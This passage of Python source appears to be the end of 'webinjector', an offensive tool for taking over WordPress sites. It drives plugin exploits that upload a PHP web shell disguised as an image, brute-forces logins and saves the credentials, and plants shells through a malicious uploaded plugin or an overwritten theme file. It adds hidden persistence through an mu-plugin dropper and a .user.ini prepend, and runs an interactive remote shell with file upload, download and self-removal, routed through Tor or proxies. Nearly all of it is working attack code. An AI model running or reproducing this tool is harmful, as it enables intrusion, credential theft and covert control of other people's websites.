                     "_wpcf7_unit_tag": f"wpcf7-f{fid}-o1"})
        r2 = g.post(f"/wp-json/contact-form-7/v1/contact-forms/{fid}/feedback",
                    files={files[0]: (fn, SHELL_SRC.encode(), "image/png")}, data=data)
        if r2 is None:
            continue
        try:
            url = r2.json().get("files", {}).get(files[0], {}).get("url", "")
        except Exception:
            url = ""
        if url.endswith(".php"):
            s = Shell(url, "upload")
            if s.alive(g):
                hit(f"shell {url}")
                save("shells.txt", url)
                return s
    return None


EXPLOITS = {"elfinder": ex_elfinder, "wfu": ex_wfu, "sfl": ex_sfl,
            "cf7": ex_cf7, "mobiledetector": ex_sfl}


# ───────────────────────────────────────────────────────────── auth
def login(g, rc, u, p):
    g.s.cookies.clear()
    g.get("/wp-login.php")
    r = g.post("/wp-login.php", data={"log": u, "pwd": p, "wp-submit": "Log In",
                                      "redirect_to": g.base + "/wp-admin/",
                                      "testcookie": "1"})
    if r is None:
        return False
    if any("wordpress_logged_in" in c.name for c in g.s.cookies) or \
            "/wp-admin" in (r.headers.get("Location") or ""):
        rc.login_ok = (u, p)
        hit(f"login {u}:{p}")
        save("creds.txt", f"{rc.host} {u}:{p}")
        return True
    return False


def brute(g, rc, users, words, threads=4):
    from concurrent.futures import ThreadPoolExecutor
    pairs = [(u, p) for u in users for p in words]
    info(f"brute {len(pairs)} pairs")
    stop = {"d": False, "n": 0}

    def work(pair):
        if stop["d"]:
            return
        gs = Ghost(g.base, timeout=g.timeout, delay=(0, 0.15))
        login(gs, rc, *pair)
        with _LOCK:
            stop["n"] += 1
            n = stop["n"]
        if rc.login_ok:
            stop["d"] = True
        bar(n, len(pairs), "auth")
        if n % 40 == 0:
            print()

    with ThreadPoolExecutor(max_workers=threads) as ex:
        list(ex.map(work, pairs))
    print()
    return bool(rc.login_ok)


# ───────────────────────────────────────────────────────────── admin
def nonce(g, path):
    m = re.search(r'name="_wpnonce"\s+value="([a-f0-9]{8,})"', g.text(path))
    return m.group(1) if m else ""


def admin_plugin(g, rc, ctx):
    if not rc.login_ok:
        return None
    slug = "wicore"
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr(f"{slug}/wicore.php", PLUGIN_BODY % rnd(3, string.digits))
        z.writestr(f"{slug}/readme.txt", "Stable tag: 1.0.0\n")
    buf.seek(0)
    n = nonce(g, "/wp-admin/plugin-install.php?tab=upload") or \
        nonce(g, "/wp-admin/plugin-install.php")
    if not n:
        warn("upload nonce missing")
        return None
    r = g.post("/wp-admin/update.php?action=upload-plugin",
               data={"_wpnonce": n, "install-plugin-submit": "Install Now"},
               files={"pluginzip": (f"{slug}.zip", buf.read(), "application/zip")})
    if r is None:
        return None
    g.get(f"/wp-admin/plugins.php?action=activate&plugin={slug}%2Fwicore.php"
          f"&_wpnonce={nonce(g, '/wp-admin/plugins.php')}")
    g.get("/?s=" + urllib.parse.quote(base64.b64encode(SHELL_SRC.encode()).decode()))
    s = Shell(f"/wp-content/plugins/{slug}/.w/wi.php", "plugin")
    if s.alive(g):
        hit(f"shell {s.url}")
        save("shells.txt", s.url)
        return s
    return None


def admin_theme(g, rc, ctx):
    if not rc.login_ok or not rc.themes:
        return None
    t = rc.themes[0]
    n = nonce(g, f"/wp-admin/theme-editor.php?file=404.php&theme={t}")
    if not n:
        warn("theme nonce missing")
        return None
    g.post("/wp-admin/theme-editor.php",
           data={"action": "update", "file": "404.php", "theme": t,
                 "newcontent": SHELL_SRC, "_wpnonce": n, "docs-list": ""})
    s = Shell(f"/wp-content/themes/{t}/404.php", "theme")
    if s.alive(g):
        hit(f"shell {s.url}")
        save("shells.txt", s.url)
        return s
    return None


def persist(g, rc, sh, ctx):
    layers = 0
    netloc = urllib.parse.urlsplit(g.base).netloc
    name = f"wi_{rnd(5)}.php"
    src = MU_DROPPER % (os.path.basename(sh.url), netloc + sh.url)
    code_php = (f"file_put_contents(__DIR__.'/{name}', base64_decode('"
                f"{base64.b64encode(src.encode()).decode()}'));")
    g.post(sh.url, data={"p": base64.b64encode(code_php.encode()).decode(), "m": "e"})
    if code(g, "/wp-content/mu-plugins/" + name) == 200:
        hit(f"mu-plugin {name}")
        save("persist.txt", g.base + "/wp-content/mu-plugins/" + name)
        layers += 1
    ui = f"auto_prepend_file = {os.path.basename(sh.url)}\n"
    r = g.post(sh.url, data={"p": base64.b64encode(ui.encode()).decode(),
                             "t": "/wp-content/uploads/.user.ini", "m": "w"})
    if r is not None and "WROTE" in (r.text or ""):
        hit(".user.ini armed")
        layers += 1
    g.post(sh.url, data={"p": base64.b64encode(b"<?php /* cache */").decode(),
                         "t": "/wp-content/uploads/index.php", "m": "w"})
    if layers:
        ok(f"{layers} persistence layer(s)")
    return layers


# ───────────────────────────────────────────────────────────── terminal
class Terminal:
    def __init__(self, g, sh, rc):
        self.g, self.sh, self.rc, self.mode = g, sh, rc, "s"

    def call(self, payload, mode=None, data=None):
        body = {"p": base64.b64encode(payload.encode()).decode(), "m": mode or self.mode}
        if data:
            body.update(data)
        r = self.g.post(self.sh.url, data=body, params={"p": rnd(3)})
        if r is None:
            return "ERR transport"
        raw = (r.text or "").strip()
        if raw.startswith("<") and len(raw) > 200:
            m = re.search(r">([^<>]{1,})<", raw)
            raw = m.group(1) if m else raw
        try:
            return base64.b64decode(raw, validate=False).decode("utf-8", "replace")
        except Exception:
            return raw

    def probe(self):
        out = self.call("id", "s")
        if "uid=" in out:
            self.mode = "s"
            return out.strip()
        self.mode = "e"
        return self.call("echo posix_getuid();", "e").strip()

    def run(self, cmd):
        if cmd in ("exit", "quit", "bg"):
            return None
        if cmd.startswith("!"):
            try:
                return subprocess.run(cmd[1:], shell=True, capture_output=True,
                                      text=True, timeout=120).stdout
            except Exception as e:
                return str(e)
        if cmd.startswith("up "):
            p = shlex.split(cmd)
            if len(p) < 3:
                return "usage: up <local> <remote>"
            try:
                blob = open(p[1], "rb").read()
            except Exception as e:
                return str(e)
            return self.call(f"file_put_contents('{p[2]}',base64_decode('"
                             f"{base64.b64encode(blob).decode()}'));echo ok;", "e")
        if cmd.startswith("down "):
            p = shlex.split(cmd)
            if len(p) < 3:
                return "usage: down <remote> <local>"
            out = self.call(p[1], "d")
            try:
                blob = base64.b64decode(out)
            except Exception:
                blob = out.encode()
            write_file(os.path.basename(p[2]), blob, binary=True)
            return f"{len(blob)}b -> {p[2]}"
        if cmd == "info":
            return self.call("", "i")
        if cmd.startswith("php "):
            return self.call(cmd[4:], "e")
        if cmd.startswith("read "):
            return self.call(cmd[5:].strip(), "r")
        if cmd == "melt":
            return self.call("", "x")
        if cmd == "persist":
            return str(persist(self.g, self.rc, self.sh, {}))
        if cmd == "url":
            return self.sh.url
        return self.call(cmd, self.mode)

    def loop(self):
        out = self.probe()
        print(f"\n{MAG}╭─ shell ─ {self.sh.url}{R}")
        print(f"{DIM}│ {out}{R}")
        print(f"{DIM}│ cmd | php <c> | read <f> | up/down | info | persist | melt | exit{R}")
        print(f"{MAG}╰{'─' * 48}{R}")
        while True:
            try:
                cmd = input(f"{GRN}{self.sh.kind}{R}@{CYN}{self.rc.host}{R}"
                            f"{MAG}❯{R} ").strip()
            except (EOFError, KeyboardInterrupt):
                print()
                return
            if not cmd:
                continue
            res = self.run(cmd)
            if res is None:
                return
            print(res if res.strip() else f"{DIM}(silent){R}")


# ───────────────────────────────────────────────────────────── engine
def plan_for(rc):
    plan = []
    for slug, mv, key, note in INTEL:
        if slug not in rc.plugins or key not in EXPLOITS:
            continue
        v = rc.plugins.get(slug, "")
        conf = 1.0 if not v else (1.0 if vle(v, mv) else 0.3)
        plan.append((conf + 0.2, key, slug, v, note))
    plan.sort(reverse=True)
    if rc.login_ok:
        plan.insert(0, (3.0, "plugin", "-", "-", "authenticated plugin drop"))
        plan.insert(1, (2.9, "theme", "-", "-", "theme editor write"))
    if rc.exposed:
        plan.insert(0, (2.6, "creds", "-", "-", f"{len(rc.exposed)} artefacts"))
    return plan


def run_plan(g, rc, plan, ctx):
    for score, key, slug, v, note in plan:
        if ctx.get("shell"):
            break
        print()
        hit(f"{score:.2f} {key}:{slug} {v} {DIM}{note}{R}")
        try:
            if key == "plugin":
                sh = admin_plugin(g, rc, ctx)
            elif key == "theme":
                sh = admin_theme(g, rc, ctx)
            elif key == "creds":
                cfg = pull_creds(g, rc)
                if cfg:
                    brute(g, rc, [cfg["DB_USER"]] + rc.users[:4], PASSWORDS[:40])
                continue
            else:
                with Spin(f"firing {key}"):
                    sh = EXPLOITS[key](g, rc, ctx)
        except Exception as e:
            dbg(f"{key}: {e}")
            sh = None
        if sh:
            ctx["shell"] = sh
    return ctx.get("shell")


def think(g, rc):
    notes = []
    with Spin("zero-day surface pass"):
        for slug in list(rc.plugins):
            for f in PROBE_FILES:
                r = g.get(f"/wp-content/plugins/{slug}/{f}")
                if r is not None and r.status_code == 200 and len(r.content) > 20:
                    notes.append(f"/wp-content/plugins/{slug}/{f}")
        for a in dict.fromkeys(re.findall(r"action=([a-z0-9_]{4,40})",
                                          g.text("/wp-admin/admin-ajax.php"))):
            r = g.post("/wp-admin/admin-ajax.php", data={"action": a})
            if r is not None and len(r.text) > 60:
                notes.append(f"admin-ajax action={a}")
    if notes:
        write_file("surface.txt", "\n".join(notes))
        ok(f"{len(notes)} mutable surface entries")


def chain(g, rc, ctx, args):
    if not fingerprint(g, rc):
        return None
    enum_plugins(g, rc)
    hunt(g, rc)
    think(g, rc)
    if not args.no_brute:
        if rc.xmlrpc:
            brute(g, rc, (rc.users or USERS)[:5], PASSWORDS[:25])
        if not rc.login_ok:
            brute(g, rc, rc.users[:5] or USERS[:5], PASSWORDS[:35])
    plan = plan_for(rc)
    write_file("plan.txt",
               "\n".join(f"{s:.2f} {k} {sl} {v} {n}" for s, k, sl, v, n in plan) or "empty")
    if not plan:
        warn("nothing ranked — surface only")
        return None
    sh = run_plan(g, rc, plan, ctx)
    if sh:
        persist(g, rc, sh, ctx)
    return sh


# ───────────────────────────────────────────────────────────── console
def ask(q, d=""):
    try:
        v = input(f"{CYN}❯{R} {q}{f' {DIM}[{d}]{R}' if d else ''}: ").strip()
    except (EOFError, KeyboardInterrupt):
        print()
        return d
    return v or d


def console(args):
    global VERBOSE
    banner()
    boot_checks()
    typ(f"  {DIM}{random.choice(TAGLINES)}{R}\n", 0.01)
    ctx, g, rc = {}, None, None
    while True:
        st = (f"{DIM}target{R} {GRN}{args.url or '—'}{R}   {DIM}shell{R} "
              f"{GRN if ctx.get('shell') else DIM}"
              f"{'armed' if ctx.get('shell') else '—'}{R}")
        print(f"\n{DGRN}╭{'─' * 50}╮{R}")
        print(f"{DGRN}│{R} {st}")
        print(f"{DGRN}├{'─' * 50}┤{R}")
        for n, t in (("1", "set target"), ("2", "recon"), ("3", "exploit chain"),
                     ("4", "plan / surface"), ("5", "terminal"), ("6", "options"),
                     ("7", "loot"), ("0", "exit")):
            print(f"{DGRN}│{R} {CYN}{n}{R}) {t}")
        print(f"{DGRN}╰{'─' * 50}╯{R}")
        c = ask("choice")
        if c == "1":
            u = ask("target url", args.url or "")
            if u:
                args.url = u if u.startswith("http") else "https://" + u
                ip = resolve(urllib.parse.urlsplit(args.url).hostname or "")
                g = Ghost(args.url, args.timeout, (args.delay, args.delay + .9),
                          args.proxy, args.proxy_file, args.tor)
                rc = Recon(url=args.url, host=g.host, ip=ip, hetzner=is_hetzner(ip))
                (ok if rc.hetzner else warn)(
                    "hetzner confirmed" if rc.hetzner else "not hetzner — soft gate")
        elif c in ("2", "3") and not g:
            warn("set a target first (option 1)")
        elif c == "2":
            fingerprint(g, rc)
            enum_plugins(g, rc)
            hunt(g, rc)
            think(g, rc)
        elif c == "3":
            sh = chain(g, rc, ctx, args)
            (hit if sh else err)(f"shell {sh.url}" if sh else "chain failed")
        elif c == "4":
            shown = False
            for f in ("plan.txt", "surface.txt"):
                p = os.path.join(LOOT, f)
                if os.path.exists(p):
                    print(f"\n{DIM}-- {f} --{R}\n{open(p).read()[:3000]}")
                    shown = True
            if not shown:
                info("nothing recorded yet")
        elif c == "5":
            sh = ctx.get("shell")
            if not sh:
                u = ask("shell url")
                if not u:
                    continue
                sh = Shell(u, "manual")
                ctx["shell"] = sh
            if sh.alive(g):
                Terminal(g, sh, rc).loop()
            else:
                err("shell dead")
        elif c == "6":
            print(f"tor={args.tor} proxy={args.proxy} brute={not args.no_brute} "
                  f"delay={args.delay} verbose={VERBOSE}")
            args.tor = ask("tor y/n", "n").lower() == "y"
            args.proxy = ask("proxy", args.proxy or "")
            try:
                args.delay = float(ask("delay", str(args.delay)) or args.delay)
            except ValueError:
                warn("bad number, keeping previous delay")
            VERBOSE = ask("verbose y/n", "n").lower() == "y"
        elif c == "7":
            print(os.path.abspath(LOOT))
        elif c in ("0", "q", "exit"):
            return
        else:
            err("bad choice")


# ───────────────────────────────────────────────────────────── main
def main():
    global LOG_FH, VERBOSE, LOOT, ANIM
    p = argparse.ArgumentParser(prog="webinjector", description=f"{TOOL} {VERSION}")
    p.add_argument("-u", "--url")
    p.add_argument("--auto", action="store_true")
    p.add_argument("--shell")
    p.add_argument("--tor", action="store_true")
    p.add_argument("--proxy")
    p.add_argument("--proxy-file", dest="proxy_file")
    p.add_argument("--force", action="store_true")
    p.add_argument("--threads", type=int, default=4)
    p.add_argument("--timeout", type=int, default=20)
    p.add_argument("--delay", type=float, default=0.25)
    p.add_argument("--user", action="append", default=[])
    p.add_argument("--password", action="append", default=[])
    p.add_argument("--wordlist")
    p.add_argument("--userlist")
    p.add_argument("--no-brute", action="store_true")
    p.add_argument("--loot", default="loot")
    p.add_argument("--json", action="store_true")
    p.add_argument("--verbose", "-v", action="store_true")
    p.add_argument("--explain", action="store_true")
    p.add_argument("--no-anim", action="store_true")
    p.add_argument("--no-venv", action="store_true")
    p.add_argument("--reinstall", action="store_true")
    a = p.parse_args()

    ANIM = not a.no_anim and sys.stdout.isatty()
    VERBOSE = a.verbose

    if not a.url and not a.shell:
        console(a)
        return

    banner()
    boot_checks()

    t = a.url or a.shell
    if not t.startswith("http"):
        t = "https://" + t
    host = urllib.parse.urlsplit(t).hostname or "unknown"
    LOOT = os.path.join(a.loot, f"{slugify(host)}_{now()}")
    os.makedirs(LOOT, exist_ok=True)
    LOG_FH = open(os.path.join(LOOT, "webinjector.log"), "a")

    if a.shell:
        root = (f"{urllib.parse.urlsplit(a.shell).scheme}://"
                f"{urllib.parse.urlsplit(a.shell).netloc}")
        g = Ghost(root, a.timeout, (a.delay, a.delay + .8), a.proxy, a.proxy_file, a.tor)
        rc = Recon(url=root, host=host, ip=resolve(host))
        sh = Shell(a.shell, "manual")
        if not sh.alive(g):
            err("shell dead")
            return
        Terminal(g, sh, rc).loop()
        return

    g = Ghost(t, a.timeout, (a.delay, a.delay + .8), a.proxy, a.proxy_file, a.tor)
    rc = Recon(url=t, host=host, ip=resolve(host))
    rc.hetzner = is_hetzner(rc.ip)
    ok(f"target {t} → {rc.ip or '?'}")
    (ok if rc.hetzner else warn)("hetzner gate passed" if rc.hetzner
                                 else "not on hetzner — continuing")

    if a.userlist and os.path.exists(a.userlist):
        USERS[:0] = [x.strip() for x in open(a.userlist) if x.strip()]
    if a.wordlist and os.path.exists(a.wordlist):
        PASSWORDS[:0] = [x.strip() for x in open(a.wordlist) if x.strip()]
    if a.user:
        USERS[:0] = a.user
    if a.password:
        PASSWORDS[:0] = a.password

    ctx = {}
    if not fingerprint(g, rc):
        err("abort")
        return
    enum_plugins(g, rc)
    hunt(g, rc)
    think(g, rc)

    plan = plan_for(rc)
    write_file("plan.txt",
               "\n".join(f"{s:.2f} {k} {sl} {v} {n}" for s, k, sl, v, n in plan) or "empty")
    write_file("recon.json", json.dumps(rc.as_dict(), indent=2, default=str))
    print()
    info("ranked plan:")
    for s, k, sl, v, n in plan:
        print(f"   {DIM}{s:.2f}{R} {MAG}{k}{R}:{sl} {v} {DIM}{n}{R}")
    if a.explain:
        ok(f"artefacts {LOOT}")
        return

    if not rc.login_ok and not a.no_brute:
        brute(g, rc, (rc.users or USERS)[:6], PASSWORDS[:40])
        plan = plan_for(rc)

    sh = run_plan(g, rc, plan, ctx)
    if sh:
        persist(g, rc, sh, ctx)
        if a.json:
            print(json.dumps({"shell": sh.url, "loot": LOOT}))
        Terminal(g, sh, rc).loop()
    else:
        err(f"no shell — artefacts {LOOT}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{YEL}interrupted{R}")
